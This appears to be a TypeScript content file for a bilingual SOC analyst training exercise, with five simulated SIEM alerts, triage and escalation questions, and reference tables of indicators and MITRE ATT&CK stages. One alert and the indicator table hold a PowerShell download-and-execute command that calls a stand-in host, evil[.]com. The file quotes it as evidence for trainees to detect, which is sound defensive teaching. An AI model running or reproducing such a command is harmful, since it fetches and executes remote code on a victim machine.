import type { Block, L10n } from '../types';

// Online version of P6-2-SOC_Exercise2_Tier1Analyst_20261125.01.
const b = (en: string, fr: string): L10n => ({ en, fr });

type Alert = { id: string; sev: L10n; source: string; title: L10n; summary: L10n; raw: string; short: L10n };
const alerts: Alert[] = [
  { id: 'ALT-001', sev: b('🔴 CRITICAL', '🔴 CRITIQUE'), source: 'Windows Security / AD', short: b('DC brute force', 'Force brute sur le DC'),
    title: b('Brute force: mass failed logons on Domain Admin account', 'Force brute : échecs de connexion massifs sur un compte administrateur du domaine'),
    summary: b('Host: DC-PROD-01 | Account: administrator | Source IP: 10.10.50.88 | 51 failures in 3 min | Then 1 SUCCESS at 09:12:44', 'Hôte : DC-PROD-01 | Compte : administrator | IP source : 10.10.50.88 | 51 échecs en 3 min | Puis 1 SUCCÈS à 09:12:44'),
    raw: 'EventID=4625 x51 then EventID=4624 Account=administrator LogonType=3 src=10.10.50.88 WorkStation=UNKNOWN' },
  { id: 'ALT-002', sev: b('🔴 CRITICAL', '🔴 CRITIQUE'), source: 'EDR · CrowdStrike Falcon', short: b('PowerShell exec', 'Exécution PowerShell'),
    title: b('Malicious PowerShell download-execute on finance workstation', 'PowerShell malveillant de type téléchargement-exécution sur un poste finance'),
    summary: b('Host: FIN-WS-01 | User: m.lambert | Process: powershell.exe → IEX(New-Object Net.WebClient).DownloadString(\'http://evil[.]com/setup.ps1\') | Parent: winword.exe', 'Hôte : FIN-WS-01 | Utilisateur : m.lambert | Processus : powershell.exe → IEX(New-Object Net.WebClient).DownloadString(\'http://evil[.]com/setup.ps1\') | Parent : winword.exe'),
    raw: 'ProcessCreate Image=powershell.exe ParentImage=winword.exe CmdLine=IEX(New-Object Net.WebClient).DownloadString(http://evil[.]com/setup.ps1)' },
  { id: 'ALT-003', sev: b('🟠 HIGH', '🟠 ÉLEVÉE'), source: 'Firewall · FortiGate', short: b('C2 beacon', 'Balise C2'),
    title: b('Outbound C2 beacon to known Cobalt Strike infrastructure', 'Balise C2 sortante vers une infrastructure Cobalt Strike connue'),
    summary: b('Host: FIN-WS-01 | Dst IP: 185.130.5.253 | Port: TCP 443 | Interval: every 60s | Threat Intel: Cobalt Strike teamserver (3 feeds) | Connection count: 9 in 12 min', 'Hôte : FIN-WS-01 | IP dest. : 185.130.5.253 | Port : TCP 443 | Intervalle : toutes les 60 s | Renseignement : teamserver Cobalt Strike (3 flux) | Connexions : 9 en 12 min'),
    raw: 'src=10.20.8.45(FIN-WS-01) dst=185.130.5.253 dport=443 proto=TCP bytes=1240 interval=~60s policy=OUTBOUND-DEFAULT action=ALLOW' },
  { id: 'ALT-004', sev: b('🟠 HIGH', '🟠 ÉLEVÉE'), source: 'Windows Security Log', short: b('Credential spray', 'Pulvérisation d’identifiants'),
    title: b('Failed logon spray: 10 different accounts from same IP', 'Pulvérisation de connexions : 10 comptes différents depuis la même IP'),
    summary: b('Source IP: 192.168.1.100 | Accounts targeted: jdoe, asmith, bwilson, rlee, cmartin + 5 more | 10 failures in 2 min | No success | Pattern: 1 attempt per account (password spray)', 'IP source : 192.168.1.100 | Comptes visés : jdoe, asmith, bwilson, rlee, cmartin + 5 autres | 10 échecs en 2 min | Aucun succès | Schéma : 1 tentative par compte (password spray)'),
    raw: 'EventID=4625 x10 Accounts=[jdoe,asmith,bwilson,rlee,cmartin,...] src=192.168.1.100 LogonType=3 FailReason=0xC000006A' },
  { id: 'ALT-005', sev: b('🟡 MEDIUM', '🟡 MOYENNE'), source: 'Proxy / Web Gateway', short: b('Suspicious domain', 'Domaine suspect'),
    title: b('Repeated access to newly registered domain: possible C2 check-in', 'Accès répétés à un domaine récemment enregistré : possible contact C2'),
    summary: b('Host: HR-WS-03 | User: k.nasser | Domain: secure-update-cdn[.]xyz | Registered: 3 days ago | Requests: 14 in 12 min | User-Agent: Mozilla/4.0 (compatible; MSIE 6.0), outdated and suspicious', 'Hôte : HR-WS-03 | Utilisateur : k.nasser | Domaine : secure-update-cdn[.]xyz | Enregistré : il y a 3 jours | Requêtes : 14 en 12 min | User-Agent : Mozilla/4.0 (compatible; MSIE 6.0), obsolète et suspect'),
    raw: "src=10.30.2.17(HR-WS-03) dst=secure-update-cdn[.]xyz method=GET status=200 bytes=412 UA='Mozilla/4.0 (MSIE 6.0)' domain_age=3days" },
];

const decisions: L10n[] = [
  b('(A) Escalate to Tier 2', '(A) Escalader au niveau 2'),
  b('(B) Investigate further (stay Tier 1)', '(B) Approfondir (rester au niveau 1)'),
  b('(C) Close as false positive', '(C) Clore comme faux positif'),
];

export const p62Content: Block[] = [
  { type: 'h2', id: 'overview', text: b('You are the Tier 1 analyst', 'Vous êtes l’analyste de niveau 1') },
  { type: 'p', text: b('Five alerts. One queue. Limited context. What do you do?', 'Cinq alertes. Une file. Peu de contexte. Que faites-vous ?') },
  { type: 'table', head: [b('Role', 'Rôle'), b('Format', 'Format'), b('Time', 'Durée'), b('Tools', 'Outils')], rows: [
    [b('Tier 1 SOC analyst', 'Analyste SOC niveau 1'), b('Individual → group debate', 'Individuel → débat en groupe'), b('20 min individual + 15 min class', '20 min en individuel + 15 min en classe'), b('SIEM, EDR, Threat Intel, Firewall', 'SIEM, EDR, renseignement sur les menaces, pare-feu')],
  ] },

  { type: 'h2', id: 'queue', text: b('Your SIEM queue · 5 active alerts', 'Votre file SIEM · 5 alertes actives') },
  { type: 'p', text: b('It is 09:14 on a Monday morning. Your SIEM dashboard shows the following five alerts, all triggered within the last 12 minutes. You are the only analyst on shift. Study each alert carefully before answering the questions.', 'Il est 09:14, un lundi matin. Votre tableau de bord SIEM affiche les cinq alertes suivantes, toutes déclenchées au cours des 12 dernières minutes. Vous êtes le seul analyste de service. Étudiez chaque alerte avec attention avant de répondre aux questions.') },
  ...alerts.flatMap((a): Block[] => [
    { type: 'message', label: { en: `${a.sev.en} · ${a.id}`, fr: `${a.sev.fr} · ${a.id}` }, meta: { en: `${a.source} · ${a.title.en}`, fr: `${a.source} · ${a.title.fr}` }, lines: [a.summary] },
    { type: 'code', lang: 'text', title: `${a.id} · raw event`, copy: false, code: a.raw },
  ]),
  { type: 'callout', tone: 'tip', title: b('Note', 'Remarque'), text: b('No definitive wrong answers, but every answer must be reasoned. You will be asked to defend your prioritization in open debate. Pay attention to which alerts share the same source host.', 'Pas de mauvaise réponse définitive, mais chaque réponse doit être argumentée. Vous devrez défendre votre priorisation lors d’un débat ouvert. Faites attention aux alertes qui partagent le même hôte source.') },

  { type: 'h2', id: 'part-1', text: b('Part 1 · Alert prioritization and triage', 'Partie 1 · Priorisation et tri des alertes') },
  { type: 'step', n: 'Q1', title: b('Prioritize all five alerts from highest to lowest severity. Justify each ranking in one sentence.', 'Classez les cinq alertes de la plus grave à la moins grave. Justifiez chaque rang en une phrase.'), blocks: [
    { type: 'p', text: b('Consider: impact potential, confidence of the IoC, active vs. passive threat, and whether alerts are linked.', 'Tenez compte de : l’impact potentiel, la fiabilité de l’IoC, la menace active ou passive, et les liens entre alertes.') },
    { type: 'question', q: { id: 'p62-q1', kind: 'table', prompt: b('Your ranking', 'Votre classement'), columns: [b('Rank', 'Rang'), b('Alert ID', 'ID de l’alerte'), b('Your justification (1 sentence)', 'Votre justification (1 phrase)')], rows: 5, rowLabels: ['#1', '#2', '#3', '#4', '#5'] } },
  ] },
  { type: 'step', n: 'Q2', title: b('For your #1 alert, apply the 5 triage questions. Write a structured triage note.', 'Pour votre alerte n°1, appliquez les 5 questions de tri. Rédigez une note de tri structurée.'), blocks: [
    { type: 'question', q: { id: 'p62-q2-id', kind: 'short', prompt: b('5-question triage note · Alert ID', 'Note de tri en 5 questions · ID de l’alerte'), placeholder: 'ALT-00…' } },
    { type: 'question', q: { id: 'p62-q2-1', kind: 'long', prompt: b('1. Is it real or a false positive?', '1. Est-ce réel ou un faux positif ?'), hint: b('What evidence supports or contradicts malicious intent, etc.', 'Quels éléments confirment ou contredisent une intention malveillante, etc.') } },
    { type: 'question', q: { id: 'p62-q2-2', kind: 'long', prompt: b('2. What is the asset?', '2. Quel est l’actif ?'), hint: b('Source host, user account, asset sensitivity, blast radius, etc.', 'Hôte source, compte utilisateur, sensibilité de l’actif, rayon d’impact, etc.') } },
    { type: 'question', q: { id: 'p62-q2-3', kind: 'long', prompt: b('3. What is the user?', '3. Quel est l’utilisateur ?'), hint: b('Administrator, regular, service account, etc.', 'Administrateur, standard, compte de service, etc.') } },
    { type: 'question', q: { id: 'p62-q2-4', kind: 'long', prompt: b('4. What is the timeline?', '4. Quelle est la chronologie ?'), hint: b('First time, recurring, happening now, etc.', 'Première fois, récurrent, en cours, etc.') } },
    { type: 'question', q: { id: 'p62-q2-5', kind: 'long', prompt: b('5. What is the impact if it is true?', '5. Quel est l’impact si c’est réel ?'), hint: b('Data at risk, lateral movement possible, active session, etc.', 'Données en danger, mouvement latéral possible, session active, etc.') } },
  ] },

  { type: 'h2', id: 'part-2', text: b('Part 2 · Escalation decisions and alert correlation', 'Partie 2 · Décisions d’escalade et corrélation des alertes') },
  { type: 'step', n: 'Q3', title: b('For each alert, make a disposition decision and justify it.', 'Pour chaque alerte, prenez une décision de traitement et justifiez-la.'), blocks: [
    { type: 'p', text: b('Choices: (A) Escalate to Tier 2 | (B) Investigate further (stay Tier 1) | (C) Close as false positive', 'Choix : (A) Escalader au niveau 2 | (B) Approfondir (rester au niveau 1) | (C) Clore comme faux positif') },
    ...alerts.flatMap((a): Block[] => [
      { type: 'h3', text: { en: `${a.id} · ${a.short.en}`, fr: `${a.id} · ${a.short.fr}` } },
      { type: 'question', q: { id: `p62-q3-${a.id.slice(-1)}`, kind: 'single', prompt: b('Decision', 'Décision'), options: decisions } },
      { type: 'question', q: { id: `p62-q3-${a.id.slice(-1)}-why`, kind: 'long', prompt: b('Justification + what you would tell Tier 2 (if escalating)', 'Justification + ce que vous diriez au niveau 2 (en cas d’escalade)') } },
    ]),
  ] },
  { type: 'step', n: 'Q4', title: b('Alert correlation: which alerts are likely part of the SAME attack chain? Draw the sequence.', 'Corrélation : quelles alertes font probablement partie de la MÊME chaîne d’attaque ? Dessinez la séquence.'), blocks: [
    { type: 'list', ordered: true, items: [
      b('Hint: one host appears in multiple alerts. What does the kill chain look like?', 'Indice : un hôte apparaît dans plusieurs alertes. À quoi ressemble la chaîne d’attaque ?'),
      b('Label each stage: Initial Access → Execution → C2 → (potential next step?) (Ref: MITRE ATT&CK)', 'Nommez chaque étape : Initial Access → Execution → C2 → (étape suivante possible ?) (Réf. : MITRE ATT&CK)'),
      b('Which alert is the entry point? Which is post-compromise?', 'Quelle alerte est le point d’entrée ? Laquelle est post-compromission ?'),
    ] },
    { type: 'callout', tone: 'tip', title: b('Attack chain hint', 'Indice sur la chaîne d’attaque'), text: b('In a real incident, multiple SIEM alerts rarely describe independent events. Look for shared hostnames, user accounts or IP addresses across alerts. When two alerts share a host, they may be different stages of the same attack.', 'Dans un incident réel, plusieurs alertes SIEM décrivent rarement des événements indépendants. Cherchez les noms d’hôtes, comptes ou adresses IP communs. Quand deux alertes partagent un hôte, elles peuvent être des étapes différentes de la même attaque.') },
    { type: 'question', q: { id: 'p62-q4', kind: 'long', prompt: b('Your attack chain (alerts, stages, entry point, post-compromise)', 'Votre chaîne d’attaque (alertes, étapes, point d’entrée, post-compromission)'), hint: b('For example: ALT-00x (stage) → ALT-00y (stage) → …', 'Par exemple : ALT-00x (étape) → ALT-00y (étape) → …') } },
    { type: 'question', q: { id: 'p62-q4-draw', kind: 'evidence', prompt: b('Your drawing (optional)', 'Votre schéma (facultatif)') } },
  ] },
  { type: 'step', n: 'Q5', title: b('Write the escalation message you would send to your Tier 2 analyst right now.', 'Rédigez le message d’escalade que vous enverriez maintenant à votre analyste de niveau 2.'), blocks: [
    { type: 'p', text: b('Your message must include: (1) affected host(s), (2) your hypothesis in one sentence, (3) what you have already done, (4) what you need Tier 2 to do.', 'Votre message doit contenir : (1) le ou les hôtes touchés, (2) votre hypothèse en une phrase, (3) ce que vous avez déjà fait, (4) ce que vous attendez du niveau 2.') },
    { type: 'message', label: b('To: Tier 2 analyst', 'À : analyste niveau 2'), meta: b('From: Tier 1 (you) · Time: 09:14', 'De : niveau 1 (vous) · Heure : 09:14'), lines: [b('Write your subject and message below.', 'Rédigez votre objet et votre message ci-dessous.')] },
    { type: 'question', q: { id: 'p62-q5-subject', kind: 'short', prompt: b('Subject', 'Objet') } },
    { type: 'question', q: { id: 'p62-q5', kind: 'long', prompt: b('Message', 'Message') } },
  ] },

  { type: 'h2', id: 'reference', text: b('Reference · Tier 1 decision framework', 'Référence · Cadre de décision du niveau 1') },
  { type: 'h3', text: b('Alert severity classification matrix', 'Matrice de classification de la gravité') },
  { type: 'table', head: [b('Severity', 'Gravité'), b('Response SLA', 'Délai de réponse'), b('Escalate to Tier 2?', 'Escalader au niveau 2 ?'), b('Typical examples', 'Exemples typiques')], rows: [
    [b('CRITICAL', 'CRITIQUE'), b('Immediate (<5 min)', 'Immédiat (<5 min)'), b('Yes, immediately', 'Oui, immédiatement'), b('Active compromise, C2 confirmed, data exfil in progress, domain admin login', 'Compromission active, C2 confirmé, exfiltration en cours, connexion administrateur du domaine')],
    [b('HIGH', 'ÉLEVÉE'), '< 15 min', b('Yes, within 15 min', 'Oui, sous 15 min'), b('Malware execution, credential success after spray, policy violation on sensitive host', 'Exécution de malware, connexion réussie après pulvérisation, violation de politique sur un hôte sensible')],
    [b('MEDIUM', 'MOYENNE'), '< 1 h', b('If confirmed malicious', 'Si la malveillance est confirmée'), b('Suspicious outbound, policy anomaly, unusual user behavior, single failed auth', 'Trafic sortant suspect, anomalie de politique, comportement inhabituel, échec d’authentification isolé')],
    [b('LOW', 'FAIBLE'), '< 4 h', b('Rarely', 'Rarement'), b('Benign scan, misconfiguration, known false positive pattern', 'Scan bénin, mauvaise configuration, faux positif connu')],
  ] },
  { type: 'h3', text: b('IoC quick reference for this exercise', 'Référence rapide des IoC de l’exercice') },
  { type: 'table', head: [b('Indicator', 'Indicateur'), b('Type', 'Type'), b('Threat context', 'Contexte de menace')], rows: [
    ['185.130.5.253', 'IP / C2', b('Confirmed Cobalt Strike teamserver. Listed on 3 threat intel feeds. Active since 6 days ago.', 'Teamserver Cobalt Strike confirmé. Présent dans 3 flux de renseignement. Actif depuis 6 jours.')],
    ['evil[.]com/setup.ps1', 'URL / Dropper', b('Malware download URL. Serves PowerShell payload. Associated with Emotet loader variants.', 'URL de téléchargement de malware. Sert une charge PowerShell. Associée à des variantes du chargeur Emotet.')],
    ['secure-update-cdn[.]xyz', 'Domain / C2', b('Newly registered (3 days). DGA-like pattern. 200 OK responses of uniform small size = beacon behavior.', 'Enregistré récemment (3 jours). Motif de type DGA. Réponses 200 OK de petite taille uniforme = comportement de balise.')],
    ['192.168.1.100', b('Internal IP', 'IP interne'), b('Not in asset inventory. Possible rogue device, compromised machine or attacker pivot point.', 'Absente de l’inventaire. Appareil illégitime, machine compromise ou point de pivot possible.')],
    ['10.10.50.88', b('Internal IP', 'IP interne'), b('Not in asset inventory. Unknown machine attempting domain admin brute force: critical.', 'Absente de l’inventaire. Machine inconnue tentant une force brute sur l’administrateur du domaine : critique.')],
  ] },
  { type: 'h3', text: b('MITRE ATT&CK stages relevant to this exercise', 'Étapes MITRE ATT&CK utiles pour l’exercice') },
  { type: 'table', head: [b('ATT&CK tactic', 'Tactique ATT&CK'), b('Technique (ID)', 'Technique (ID)'), b('Observable in this exercise', 'Observable dans l’exercice')], rows: [
    ['Initial Access', 'Phishing (T1566)', b('winword.exe as parent of powershell.exe: likely malicious email attachment.', 'winword.exe parent de powershell.exe : probablement une pièce jointe malveillante.')],
    ['Execution', 'PowerShell (T1059.001)', b('IEX DownloadString: download-and-execute technique. High confidence malicious.', 'IEX DownloadString : technique de téléchargement-exécution. Malveillance très probable.')],
    ['Command & Control', 'Encrypted Channel (T1573)', b('Cobalt Strike beacon on TCP 443: regular interval, small fixed payload.', 'Balise Cobalt Strike sur TCP 443 : intervalle régulier, petite charge fixe.')],
    ['Credential Access', 'Brute Force (T1110.001/003)', b('Both ALT-001 (brute force) and ALT-004 (password spray) target credentials.', 'ALT-001 (force brute) et ALT-004 (pulvérisation) visent toutes deux les identifiants.')],
    ['Discovery / Lateral', 'Remote Services (T1021)', b('Successful domain admin logon from unknown IP after brute force = potential pivot.', 'Connexion administrateur du domaine réussie depuis une IP inconnue après force brute = pivot potentiel.')],
  ] },
  { type: 'callout', tone: 'checkpoint', title: b('Learning objective', 'Objectif pédagogique'), text: b('After this exercise: (1) prioritize alerts using severity, confidence and asset impact; (2) apply the 5-question triage framework; (3) recognize correlated alerts as a single attack chain; (4) write a concise, actionable Tier 2 escalation message.', 'À l’issue de cet exercice : (1) prioriser les alertes selon la gravité, la fiabilité et l’impact sur l’actif ; (2) appliquer le cadre de tri en 5 questions ; (3) reconnaître des alertes corrélées comme une seule chaîne d’attaque ; (4) rédiger un message d’escalade au niveau 2 concis et exploitable.') },
];
